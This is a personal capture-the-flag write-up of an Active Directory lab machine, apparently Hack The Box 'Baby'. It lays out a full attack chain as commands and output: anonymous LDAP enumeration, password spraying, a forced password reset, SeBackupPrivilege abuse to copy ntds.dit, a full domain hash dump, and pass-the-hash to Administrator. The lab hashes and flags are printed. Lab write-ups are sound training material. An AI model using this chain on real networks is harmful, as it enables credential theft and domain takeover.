
## Summary
- Attack path in 3 lines:


## Lessons learned
- LDAP is great for looking (phone book for AD)
- SMB file and resource sharing, authentication to domain - login proves if a credential is valid - logon against the DC when nxc smb authenticates
- nxe ldap users could omit accounts! LDAPsearch can hide users!
- almost overlooked `STATUS_PASSWORD_MUST_CHANGE` which is a valuable information - google how to exploit or change password, respectively!
## Credentials and loot
(user, password, hash, key, flag: where I found each)



## 1. Reconnaissance
### Nmap full port scan
``` sh
└─$ nmap -T4 -p- 10.129.234.71 -sV            
Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-11 10:20 -0500
Nmap scan report for 10.129.234.71
Host is up (0.091s latency).
Not shown: 65515 filtered tcp ports (no-response)
PORT      STATE SERVICE       VERSION
53/tcp    open  domain        Simple DNS Plus
88/tcp    open  kerberos-sec  Microsoft Windows Kerberos (server time: 2026-12-11 16:12:01Z)
135/tcp   open  msrpc         Microsoft Windows RPC
139/tcp   open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp   open  ldap          Microsoft Windows Active Directory LDAP (Domain: baby.vl, Site: Default-First-Site-Name)
445/tcp   open  microsoft-ds?
593/tcp   open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp   open  tcpwrapped
3268/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: baby.vl, Site: Default-First-Site-Name)
3269/tcp  open  tcpwrapped
3389/tcp  open  ms-wbt-server Microsoft Terminal Services
5985/tcp  open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
9389/tcp  open  mc-nmf        .NET Message Framing
49664/tcp open  msrpc         Microsoft Windows RPC
49669/tcp open  msrpc         Microsoft Windows RPC
51598/tcp open  msrpc         Microsoft Windows RPC
55905/tcp open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
55906/tcp open  msrpc         Microsoft Windows RPC
58221/tcp open  msrpc         Microsoft Windows RPC
58236/tcp open  msrpc         Microsoft Windows RPC
Service Info: Host: BABYDC; OS: Windows; CPE: cpe:/o:microsoft:windows
```

**Key findings:** 
- 389/636/3268 LDAP — anonymous bind + anonymous search confirmed (objects returned with no creds) — high — `ldapsearch -x -H ldap://10.129.234.71 -b "DC=baby,DC=vl" "(objectClass=user)" sAMAccountName description pwdLastSet`
- 139/445 SMB — null/guest session, share enum, RID cycle for the user list — med — `nxc smb 10.129.234.71 -u '' -p '' --shares --users --rid-brute`
- 88/tcp Kerberos — user enum + AS-REP roast once you have names — med — `kerbrute userenum --dc 10.129.234.71 -d baby.vl users.txt` then `GetNPUsers.py baby.vl/ -dc-ip 10.129.234.71 -usersfile users.txt -no-pass -format hashcat`

## 2. Enumeration

### SMB null-auth (dead end)

**Summary**
> Confirmed anonymous SMB-login and tried no-auth enumeration of shares, users, and policies but DC is configured to reject anonymous SAMR/LSA

anonymous login succeeded 
```
└─$ smbclient -N -L //10.129.234.71
Anonymous login successful

        Sharename       Type      Comment
        ---------       ----      -------
Reconnecting with SMB1 for workgroup listing.
do_connect: Connection to 10.129.234.71 failed (Error NT_STATUS_RESOURCE_NAME_NOT_FOUND)
Unable to connect with SMB1 -- no workgroup available
```

enumerating shares,users, and policies as anon
```
└─$ nxc smb 10.129.234.71 -u '' -p '' --shares                                          
SMB         10.129.234.71   445    BABYDC           [*] Windows Server 2022 Build 20348 x64 (name:BABYDC) (domain:baby.vl) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.129.234.71   445    BABYDC           [+] baby.vl\: 
SMB         10.129.234.71   445    BABYDC           [-] Error enumerating shares: STATUS_ACCESS_DENIED
```

```
└─$ nxc smb 10.129.234.71 -u '' -p '' --users 
SMB         10.129.234.71   445    BABYDC           [*] Windows Server 2022 Build 20348 x64 (name:BABYDC) (domain:baby.vl) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.129.234.71   445    BABYDC           [+] baby.vl\: 

```

```
└─$ nxc smb 10.129.234.71 -u '' -p '' --pass-pol
SMB         10.129.234.71   445    BABYDC           [*] Windows Server 2022 Build 20348 x64 (name:BABYDC) (domain:baby.vl) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.129.234.71   445    BABYDC           [+] baby.vl\: 

```




### LDAP
**Summary:**
LDAP anonymous bind to extract users successfully. 

**LDAP anonymous bind** (important lesson! Overlooked one user)
```
└─$ nxc ldap 10.129.234.71 -u '' -p '' --users 
LDAP        10.129.234.71   389    BABYDC           [*] Windows Server 2022 Build 20348 (name:BABYDC) (domain:baby.vl) (signing:None) (channel binding:No TLS cert) 
LDAP        10.129.234.71   389    BABYDC           [+] baby.vl\: 
LDAP        10.129.234.71   389    BABYDC           [*] Enumerated 9 domain users: baby.vl
LDAP        10.129.234.71   389    BABYDC           -Username-                    -Last PW Set-       -BadPW-  -Description-                                                                                      
LDAP        10.129.234.71   389    BABYDC           Guest                         <never>             0        Built-in account for guest access to the computer/domain                                           
LDAP        10.129.234.71   389    BABYDC           Jacqueline.Barnett            2021-11-21 10:11:03 0                                                                                                           
LDAP        10.129.234.71   389    BABYDC           Ashley.Webb                   2021-11-21 10:11:03 0                                                                                                           
LDAP        10.129.234.71   389    BABYDC           Hugh.George                   2021-11-21 10:11:03 0                                                                                                           
LDAP        10.129.234.71   389    BABYDC           Leonard.Dyer                  2021-11-21 10:11:03 0                                                                                                           
LDAP        10.129.234.71   389    BABYDC           Connor.Wilkinson              2021-11-21 10:11:08 0                                                                                                           
LDAP        10.129.234.71   389    BABYDC           Joseph.Hughes                 2021-11-21 10:11:08 0                                                                                                           
LDAP        10.129.234.71   389    BABYDC           Kerry.Wilson                  2021-11-21 10:11:08 0                                                                                                           
LDAP        10.129.234.71   389    BABYDC           Teresa.Bell                   2021-11-21 10:14:37 0        Set initial password to BabyStart123!                                                              
```

Login failure with found creds
```
└─$ nxc smb 10.129.234.71 -u Teresa.Bell -p 'BabyStart123!' -d baby.vl
SMB         10.129.234.71   445    BABYDC           [*] Windows Server 2022 Build 20348 x64 (name:BABYDC) (domain:baby.vl) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.129.234.71   445    BABYDC           [-] baby.vl\Teresa.Bell:BabyStart123! STATUS_LOGON_FAILURE 
```

Password Spraying on users.txt list (no login)
```
└─$ nxc smb 10.129.234.71 -u users.txt -p 'BabyStart123!'            
SMB         10.129.234.71   445    BABYDC           [*] Windows Server 2022 Build 20348 x64 (name:BABYDC) (domain:baby.vl) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.129.234.71   445    BABYDC           [-] baby.vl\Jacqueline.Barnett:BabyStart123! STATUS_LOGON_FAILURE 
SMB         10.129.234.71   445    BABYDC           [-] baby.vl\Ashley.Webb:BabyStart123! STATUS_LOGON_FAILURE 
SMB         10.129.234.71   445    BABYDC           [-] baby.vl\Hugh.George:BabyStart123! STATUS_LOGON_FAILURE 
SMB         10.129.234.71   445    BABYDC           [-] baby.vl\Leonard.Dyer:BabyStart123! STATUS_LOGON_FAILURE 
SMB         10.129.234.71   445    BABYDC           [-] baby.vl\Connor.Wilkinson:BabyStart123! STATUS_LOGON_FAILURE 
SMB         10.129.234.71   445    BABYDC           [-] baby.vl\Joseph.Hughes:BabyStart123! STATUS_LOGON_FAILURE 
SMB         10.129.234.71   445    BABYDC           [-] baby.vl\Kerry.Wilson:BabyStart123! STATUS_LOGON_FAILURE 
SMB         10.129.234.71   445    BABYDC           [-] baby.vl\Teresa.Bell:BabyStart123! STATUS_LOGON_FAILURE 

```

**Command**: 
`ldapsearch -H ldap://10.10.98.130 -x -b "DC=baby,DC=vl"` watch out after flag b 
or to dump all objects 
`ldapsearch -x -H ldap://10.129.234.71 -b "DC=baby,DC=vl" "(objectClass=*)" > all_objects.ldif`
revealed: 
```
# Caroline Robinson, it, baby.vl
dn: CN=Caroline Robinson,OU=it,DC=baby,DC=vl
```
BUT how to gain info that the passw hasn't been set after expirity??

Not the password
```
└─$ smbclient -U Caroline.Robinson -L //10.129.234.71
Password for [WORKGROUP\Caroline.Robinson]:
session setup failed: NT_STATUS_PASSWORD_MUST_CHANGE

```
this indicates that the password was correct but the password has to be changed due to expirity

Change password A
```
└─$ nxc smb 10.129.234.71 -u Caroline.Robinson -p BabyStart123! -M change-password -o NEWPASS=BabyStart1234
SMB         10.129.234.71   445    BABYDC           [*] Windows Server 2022 Build 20348 x64 (name:BABYDC) (domain:baby.vl) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.129.234.71   445    BABYDC           [-] baby.vl\Caroline.Robinson:BabyStart123! STATUS_PASSWORD_MUST_CHANGE 
CHANGE-P... 10.129.234.71   445    BABYDC           [+] Successfully changed password for Caroline.Robinson
```

Change password B
```
smbpasswd -r baby.vl -U caroline.robinson
```

NEXT: ENUM with CREDS

### Enum with "Coraline.Robinson"

**smb credential enumeration of shares and groups:**  
**Shares** tell us which shares the user can read. 
**Groups** is a scope check. Group membership is live and re-checkable - could be in group `Domain Admins` -> Game changer. There's no reason to sit on a working credential without knowing what it opens.

#### Shares and Groups
```
└─$ nxc smb 10.129.234.71 -u Caroline.Robinson -p 'BabyStart1234' -d baby.vl --shares
SMB         10.129.234.71   445    BABYDC           [*] Windows Server 2022 Build 20348 x64 (name:BABYDC) (domain:baby.vl) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.129.234.71   445    BABYDC           [+] baby.vl\Caroline.Robinson:BabyStart1234 
SMB         10.129.234.71   445    BABYDC           [*] Enumerated shares
SMB         10.129.234.71   445    BABYDC           Share           Permissions     Remark
SMB         10.129.234.71   445    BABYDC           -----           -----------     ------
SMB         10.129.234.71   445    BABYDC           ADMIN$          READ            Remote Admin
SMB         10.129.234.71   445    BABYDC           C$              READ,WRITE      Default share
SMB         10.129.234.71   445    BABYDC           IPC$            READ            Remote IPC
SMB         10.129.234.71   445    BABYDC           NETLOGON        READ            Logon server share 
SMB         10.129.234.71   445    BABYDC           SYSVOL          READ            Logon server share                                  
```


```
┌──(kali㉿S1LV3RH4ND)-[~/HTB/Baby]
└─$ nxc smb 10.129.234.71 -u Caroline.Robinson -p 'BabyStart1234' -d baby.vl --groups
SMB         10.129.234.71   445    BABYDC           [*] Windows Server 2022 Build 20348 x64 (name:BABYDC) (domain:baby.vl) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.129.234.71   445    BABYDC           [+] baby.vl\Caroline.Robinson:BabyStart1234 
SMB         10.129.234.71   445    BABYDC           [-] [REMOVED] Arg moved to the ldap protocol

```
Does not show group memberships ...


## 3. Foothold (first access and user flag)

**Credentials**
```
Caroline.Robinson
BabyStart1234
```

Get access with `smbclient` and read the shares `Coraline.Robinson` has access to.
We are looking for the user.txt of `Caroline.Robinson` which is in the user's `Desktop`
**Command:**
`smbclient -U Caroline.Robinson //10.129.234.71/C$`
Retrieved user.txt with `cd` and `ls` and `more`: `c85296c4e709b0857e01559004754044`

## 4. Privilege escalation (getting admin or root rights)
Mission: check or look for information that can be used to gain privesc ... or what's the goal once we have access as non root?

Caroline.Robinson has no right to list admin dir: 
```
smb: \Users\Administrator\> l
NT_STATUS_ACCESS_DENIED listing \Users\Administrator\*
```

**Tool** to login to the Workstation
```
evil-winrm -i 10.129.234.71 -u Caroline.Robinson -p 'BabyStart1234'
```

``` powershell
*Evil-WinRM* PS C:\Users\Caroline.Robinson\Documents> whoami /priv

PRIVILEGES INFORMATION
----------------------

Privilege Name                Description                    State
============================= ============================== =======
SeMachineAccountPrivilege     Add workstations to domain     Enabled
SeBackupPrivilege             Back up files and directories  Enabled
SeRestorePrivilege            Restore files and directories  Enabled
SeShutdownPrivilege           Shut down the system           Enabled
SeChangeNotifyPrivilege       Bypass traverse checking       Enabled
SeIncreaseWorkingSetPrivilege Increase a process working set Enabled

```


### Misusing Backup Privilege by snapshotting the ntsd db
**Explanation** next steps: SeBackupPrivilege and SeRestorePrivilege can be used to extract the AD db which is `ntds.dit` from a DC and obtain every password hash in the domain. But it cannot be copied directly, we need VSS (Volume Shadow Copy Service) to create a snapshot of C: and then read `ntds.dit` from it. [Resource](https://www.hackingarticles.in/windows-privilege-escalation-sebackupprivilege/)

Create a script that generated a shadow copy 
``` powershell
set context persistent nowriters
add volume c: alias fab
create
expose %fab% z:
exit
```

executed it on the Workstation with diskshadow. Backup lies in Z: and now robocopy which requests according privileges (`SeBackupPrivileges`). 

> Robocopy is a Windows command-line file copy tool that handles large transfers and preserves attributes, while DiskShadow is a scripting tool that creates and manages Volume Shadow Copies to back up locked or live files before Robocopy copies them.

``` powershell
*Evil-WinRM* PS C:\Users\Caroline.Robinson\Documents\tmp> diskshadow /s "C:/Users/Caroline.Robinson/Documents/tmp/fab.dsh" 
Microsoft DiskShadow version 1.0
Copyright (C) 2013 Microsoft Corporation
On computer:  BABYDC,  12/12/2026 1:08:10 PM

-> set context persistent nowriters
-> add volume c: alias fab
-> create
Alias fab for shadow ID {224ab1b6-d034-42d7-92ff-6415554b56f6} set as environment variable.
Alias VSS_SHADOW_SET for shadow set ID {81f4375f-ec5b-4c75-824c-74acd0d0913c} set as environment variable.

Querying all shadow copies with the shadow copy set ID {81f4375f-ec5b-4c75-824c-74acd0d0913c}

        * Shadow copy ID = {224ab1b6-d034-42d7-92ff-6415554b56f6}               %fab%
                - Shadow copy set: {81f4375f-ec5b-4c75-824c-74acd0d0913c}       %VSS_SHADOW_SET%
                - Original count of shadow copies = 1
                - Original volume name: \\?\Volume{711fc68a-0000-0000-0000-100000000000}\ [C:\]
                - Creation time: 12/12/2026 1:08:10 PM
                - Shadow copy device name: \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy1
                - Originating machine: BabyDC.baby.vl
                - Service machine: BabyDC.baby.vl
                - Not exposed
                - Provider ID: {b5946137-7b9f-4925-af80-51abd60b20d5}
                - Attributes:  No_Auto_Release Persistent No_Writers Differential

Number of shadow copies listed: 1
-> expose %fab% z:
-> %fab% = {224ab1b6-d034-42d7-92ff-6415554b56f6}
The shadow copy was successfully exposed as z:\.
```

`ntds.dit` is protected by a PEK which is protected by the boot key (SysKey) that is stored in the SYSTEM registry hive. We need it to decrypt the hashes in `ntds.dit`
``` powershell
*Evil-WinRM* PS C:\Users\Caroline.Robinson\Documents\tmp> ls


    Directory: C:\Users\Caroline.Robinson\Documents\tmp


Mode                 LastWriteTime         Length Name
----                 -------------         ------ ----
-a----        12/12/2026   1:08 PM            615 2026-12-12_13-08-11_BABYDC.cab
-a----        12/12/2026   1:06 PM             84 fab.dsh
-a----        12/11/2026   9:21 PM       16777216 ntds.dit


```


**Command** to copy the system hive (inconsistent)
``` powershell
reg save hklm\system c:\Temp\system
```
Pulling the live hive risks a boot-key that changed after the snapshot -> **copy from the snapshot for consistency**
``` powershell
diskshadow /s C:\Users\Caroline.Robinson\Documents\tmp\fab.dsh
robocopy /b z:\windows\ntds . ntds.dit
robocopy /b z:\windows\system32\config . system
robocopy /b z:\windows\system32\config . security
```

``` powershell
*Evil-WinRM* PS C:\Users\Caroline.Robinson\Documents\tmp> ls


    Directory: C:\Users\Caroline.Robinson\Documents\tmp


Mode                 LastWriteTime         Length Name
----                 -------------         ------ ----
-a----        12/12/2026   1:56 PM            610 2026-12-12_13-56-26_BABYDC.cab
-a----        12/12/2026   1:56 PM             84 fab.dsh
-a----        12/11/2026   9:21 PM       16777216 ntds.dit
-a----         8/21/2025  11:15 AM          65536 SECURITY
-a----         8/21/2025  11:15 AM       20926464 SYSTEM
```

Download these files to attacking machine hitting download lead to error: 
``` powershell
*Evil-WinRM* PS C:\Users\Caroline.Robinson\Documents\tmp> download ntds.dit
                                        
Info: Downloading C:\Users\Caroline.Robinson\Documents\tmp\ntds.dit to ntds.dit
                                        
Error: Download failed. Check filenames or paths: uninitialized constant WinRM::FS::FileManager::EstandardError

                                        
Error: Connection timeout or error occurred: WinRM::WinRMHTTPTransportError - Could not decrypt NTLM message. ().
```

Download files through SMB:
``` powershell
└─$ smbclient //10.129.234.71/C$ -U 'Caroline.Robinson%BabyStart1234' -c 'cd Users\Caroline.Robinson\Documents\tmp; get SYSTEM; get SECURITY; get ntds.dit'
parallel_read returned NT_STATUS_IO_TIMEOUT
getting file \Users\Caroline.Robinson\Documents\tmp\SYSTEM of size 20926464 as SYSTEM getting file \Users\Caroline.Robinson\Documents\tmp\SECURITY of size 65536 as SECURITY (106.1 KiloBytes/sec) (average 106.1 KiloBytes/sec)
parallel_read returned NT_STATUS_IO_TIMEOUT
```
Setting the blocksize to 16384 shrank the SMB read blocksize and stopped the smbclient to fetch in parallel and fell back to sequential reads (`parallel_read returned NT_STATUS_IO_TIMEOUT`)
``` powershell
└─$ smbclient //10.129.234.71/C$ -U 'Caroline.Robinson%BabyStart1234' -b 16384 -c 'cd Users\Caroline.Robinson\Documents\tmp; get SYSTEM'
getting file \Users\Caroline.Robinson\Documents\tmp\SYSTEM of size 20926464 as SYSTEM (988.9 KiloBytes/sec) (average 988.9 KiloBytes/sec)
                                                                                                                                                                                                                                     
┌──(kali㉿S1LV3RH4ND)-[~/HTB/Baby/tmp]
└─$ smbclient //10.129.234.71/C$ -U 'Caroline.Robinson%BabyStart1234' -b 16384 -c 'cd Users\Caroline.Robinson\Documents\tmp; get ntds.dit'
getting file \Users\Caroline.Robinson\Documents\tmp\ntds.dit of size 16777216 as ntds.dit (2840.5 KiloBytes/sec) (average 2840.5 KiloBytes/sec)


└─$ ll
total 36884
-rw-rw-r-- 1 kali kali 16777216 Dec 12 09:48 ntds.dit
-rw-rw-r-- 1 kali kali    65536 Dec 12 09:46 SECURITY
-rw-rw-r-- 1 kali kali 20926464 Dec 12 09:48 SYSTEM
```

Extracting the NTLM hashes out of the retrieved files:
``` shell
└─$ impacket-secretsdump -ntds ntds.dit -system SYSTEM -security SECURITY LOCAL 
Impacket v0.13.1 - Copyright Fortra, LLC and its affiliated companies 

[*] Target system bootKey: 0x191d5d3fd5b0b51888453de8541d7e88
[*] Dumping cached domain logon information (domain/username:hash)
[*] Dumping LSA Secrets
[*] $MACHINE.ACC 
BABY\BABYDC$:aes256-cts-hmac-sha1-96:1a7d22edfaf3a8083f96a0270da971b4a42822181db117cf98c68c8f76bcf192
BABY\BABYDC$:aes128-cts-hmac-sha1-96:406b057cd3a92a9cc719f23b0821a45b
BABY\BABYDC$:des-cbc-md5:4c38987cba570e0b
BABY\BABYDC$:plain_password_hex:0d43eb797b84b0b440fbcb0d89fea14f8458970482b891850f2d2106c7c08447f2aa725adc71c58241311e5cebf5b75d43f5b541a43d583665ea4669bee9d1910c4ee1f4703104fccf44eb3ac2b3bb31ed1712e4fca7e416d3bd561993cd88a9750b0a04466909e51660a3fec061e9f5a51e8e10fe8c2653cd610140611ea9cd2fc1f436829369373bfb51fc5214666a9073e7a8124f4a07414ee0a7e565f24745f2ec5f134e7b7dca577813e5e82867ea33b16a1797c51703731eb1e4273db597063d62cb7f1c1a0faae15ab06aadea286b87cf6f2d28127fb948113c6b57c92a97c1aad038f958404b27f6e6d6fba5
BABY\BABYDC$:aad3b435b51404eeaad3b435b51404ee:3d538eabff6633b62dbaa5fb5ade3b4d:::
[*] DPAPI_SYSTEM 
dpapi_machinekey:0xe620195f1a5e2d71842bbad9877d7c3ca8a31eda
dpapi_userkey:0x026920834cd39c2e8ba9401c44a8869fe6be0555
[*] NL$KM 
 0000   B6 96 C7 7E 17 8A 0C DD  8C 39 C2 0A A2 91 24 44   ...~.....9....$D
 0010   A2 E4 4D C2 09 59 46 C0  7F 95 EA 11 CB 7F CB 72   ..M..YF........r
 0020   EC 2E 5A 06 01 1B 26 FE  6D A7 88 0F A5 E7 1F A5   ..Z...&.m.......
 0030   96 CD E5 3F A0 06 5E C1  A5 01 A1 CE 8C 24 76 95   ...?..^......$v.
NL$KM:b696c77e178a0cdd8c39c20aa2912444a2e44dc2095946c07f95ea11cb7fcb72ec2e5a06011b26fe6da7880fa5e71fa596cde53fa0065ec1a501a1ce8c247695
[*] Dumping Domain Credentials (domain\uid:rid:lmhash:nthash)
[*] Searching for pekList, be patient
[*] PEK # 0 found and decrypted: 41d56bf9b458d01951f592ee4ba00ea6
[*] Reading and decrypting hashes from ntds.dit 
Administrator:500:aad3b435b51404eeaad3b435b51404ee:ee4457ae59f1e3fbd764e33d9cef123d:::
Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
BABYDC$:1000:aad3b435b51404eeaad3b435b51404ee:3d538eabff6633b62dbaa5fb5ade3b4d:::
krbtgt:502:aad3b435b51404eeaad3b435b51404ee:6da4842e8c24b99ad21a92d620893884:::
baby.vl\Jacqueline.Barnett:1104:aad3b435b51404eeaad3b435b51404ee:20b8853f7aa61297bfbc5ed2ab34aed8:::
baby.vl\Ashley.Webb:1105:aad3b435b51404eeaad3b435b51404ee:02e8841e1a2c6c0fa1f0becac4161f89:::
baby.vl\Hugh.George:1106:aad3b435b51404eeaad3b435b51404ee:f0082574cc663783afdbc8f35b6da3a1:::
baby.vl\Leonard.Dyer:1107:aad3b435b51404eeaad3b435b51404ee:b3b2f9c6640566d13bf25ac448f560d2:::
baby.vl\Ian.Walker:1108:aad3b435b51404eeaad3b435b51404ee:0e440fd30bebc2c524eaaed6b17bcd5c:::
baby.vl\Connor.Wilkinson:1110:aad3b435b51404eeaad3b435b51404ee:e125345993f6258861fb184f1a8522c9:::
baby.vl\Joseph.Hughes:1112:aad3b435b51404eeaad3b435b51404ee:31f12d52063773769e2ea5723e78f17f:::
baby.vl\Kerry.Wilson:1113:aad3b435b51404eeaad3b435b51404ee:181154d0dbea8cc061731803e601d1e4:::
baby.vl\Teresa.Bell:1114:aad3b435b51404eeaad3b435b51404ee:7735283d187b758f45c0565e22dc20d8:::
baby.vl\Caroline.Robinson:1115:aad3b435b51404eeaad3b435b51404ee:5fa67a134024d41bb4ff8bfd7da5e2b5:::
[*] Kerberos keys from ntds.dit 
Administrator:aes256-cts-hmac-sha1-96:ad08cbabedff5acb70049bef721524a23375708cadefcb788704ba00926944f4
Administrator:aes128-cts-hmac-sha1-96:ac7aa518b36d5ea26de83c8d6aa6714d
Administrator:des-cbc-md5:d38cb994ae806b97
BABYDC$:aes256-cts-hmac-sha1-96:1a7d22edfaf3a8083f96a0270da971b4a42822181db117cf98c68c8f76bcf192
BABYDC$:aes128-cts-hmac-sha1-96:406b057cd3a92a9cc719f23b0821a45b
BABYDC$:des-cbc-md5:8fef68979223d645
krbtgt:aes256-cts-hmac-sha1-96:9c578fe1635da9e96eb60ad29e4e4ad90fdd471ea4dff40c0c4fce290a313d97
krbtgt:aes128-cts-hmac-sha1-96:1541c9f79887b4305064ddae9ba09e14
krbtgt:des-cbc-md5:d57383f1b3130de5
baby.vl\Jacqueline.Barnett:aes256-cts-hmac-sha1-96:851185add791f50bcdc027e0a0385eadaa68ac1ca127180a7183432f8260e084
baby.vl\Jacqueline.Barnett:aes128-cts-hmac-sha1-96:3abb8a49cf283f5b443acb239fd6f032
baby.vl\Jacqueline.Barnett:des-cbc-md5:01df1349548a206b
baby.vl\Ashley.Webb:aes256-cts-hmac-sha1-96:fc119502b9384a8aa6aff3ad659aa63bab9ebb37b87564303035357d10fa1039
baby.vl\Ashley.Webb:aes128-cts-hmac-sha1-96:81f5f99fd72fadd005a218b96bf17528
baby.vl\Ashley.Webb:des-cbc-md5:9267976186c1320e
baby.vl\Hugh.George:aes256-cts-hmac-sha1-96:0ea359386edf3512d71d3a3a2797a75db3168d8002a6929fd242eb7503f54258
baby.vl\Hugh.George:aes128-cts-hmac-sha1-96:50b966bdf7c919bfe8e85324424833dc
baby.vl\Hugh.George:des-cbc-md5:296bec86fd323b3e
baby.vl\Leonard.Dyer:aes256-cts-hmac-sha1-96:6d8fd945f9514fe7a8bbb11da8129a6e031fb504aa82ba1e053b6f51b70fdddd
baby.vl\Leonard.Dyer:aes128-cts-hmac-sha1-96:35fd9954c003efb73ded2fde9fc00d5a
baby.vl\Leonard.Dyer:des-cbc-md5:022313dce9a252c7
baby.vl\Ian.Walker:aes256-cts-hmac-sha1-96:54affe14ed4e79d9c2ba61713ef437c458f1f517794663543097ff1c2ae8a784
baby.vl\Ian.Walker:aes128-cts-hmac-sha1-96:78dbf35d77f29de5b7505ee88aef23df
baby.vl\Ian.Walker:des-cbc-md5:bcb094c2012f914c
baby.vl\Connor.Wilkinson:aes256-cts-hmac-sha1-96:55b0af76098dfe3731550e04baf1f7cb5b6da00de24c3f0908f4b2a2ea44475e
baby.vl\Connor.Wilkinson:aes128-cts-hmac-sha1-96:9d4af8203b2f9e3ecf64c1cbbcf8616b
baby.vl\Connor.Wilkinson:des-cbc-md5:fda762e362ab7ad3
baby.vl\Joseph.Hughes:aes256-cts-hmac-sha1-96:2e5f25b14f3439bfc901d37f6c9e4dba4b5aca8b7d944957651655477d440d41
baby.vl\Joseph.Hughes:aes128-cts-hmac-sha1-96:39fa92e8012f1b3f7be63c7ca9fd6723
baby.vl\Joseph.Hughes:des-cbc-md5:02f1cd9e52e0f245
baby.vl\Kerry.Wilson:aes256-cts-hmac-sha1-96:db5f7da80e369ee269cd5b0dbaea74bf7f7c4dfb3673039e9e119bd5518ea0fb
baby.vl\Kerry.Wilson:aes128-cts-hmac-sha1-96:aebbe6f21c76460feeebea188affbe01
baby.vl\Kerry.Wilson:des-cbc-md5:1f191c8c49ce07fe
baby.vl\Teresa.Bell:aes256-cts-hmac-sha1-96:8bb9cf1637d547b31993d9b0391aa9f771633c8f2ed8dd7a71f2ee5b5c58fc84
baby.vl\Teresa.Bell:aes128-cts-hmac-sha1-96:99bf021e937e1291cc0b6e4d01d96c66
baby.vl\Teresa.Bell:des-cbc-md5:4cbcdc3de6b50ee9
baby.vl\Caroline.Robinson:aes256-cts-hmac-sha1-96:6fe5d46e01d6cf9909f479fb4d7afac0bd973981dd958e730a734aa82c9e13af
baby.vl\Caroline.Robinson:aes128-cts-hmac-sha1-96:f34e6c0c8686a46eea8fd15a361601f9
baby.vl\Caroline.Robinson:des-cbc-md5:fd40190d579138df
[*] Cleaning up... 
```

Extract Admin's NTLM `ee4457ae59f1e3fbd764e33d9cef123d`
from the line `Administrator:500:aad3b435b51404eeaad3b435b51404ee:ee4457ae59f1e3fbd764e33d9cef123d:::`
and pass the NTLM to the -H flag of `evil-winrm` 

``` powershell
└─$ evil-winrm -i 10.129.234.71 -u Administrator -H 'ee4457ae59f1e3fbd764e33d9cef123d'                             

                                        
Evil-WinRM shell v4.1
                                        
Info: Establishing connection to remote endpoint
                                        
Info: Connection successful



Evil-WinRM* PS C:\Users\Administrator\Desktop> ls


    Directory: C:\Users\Administrator\Desktop


Mode                 LastWriteTime         Length Name
----                 -------------         ------ ----
-ar---        12/11/2026   9:22 PM             34 root.txt


*Evil-WinRM* PS C:\Users\Administrator\Desktop> type "C:/Users/Administrator/Desktop/root.txt"
feabfe84b9c5360ed57e4274feb856a7
```
## 5. Post-exploitation

## Dead ends (what I tried and failed)
-
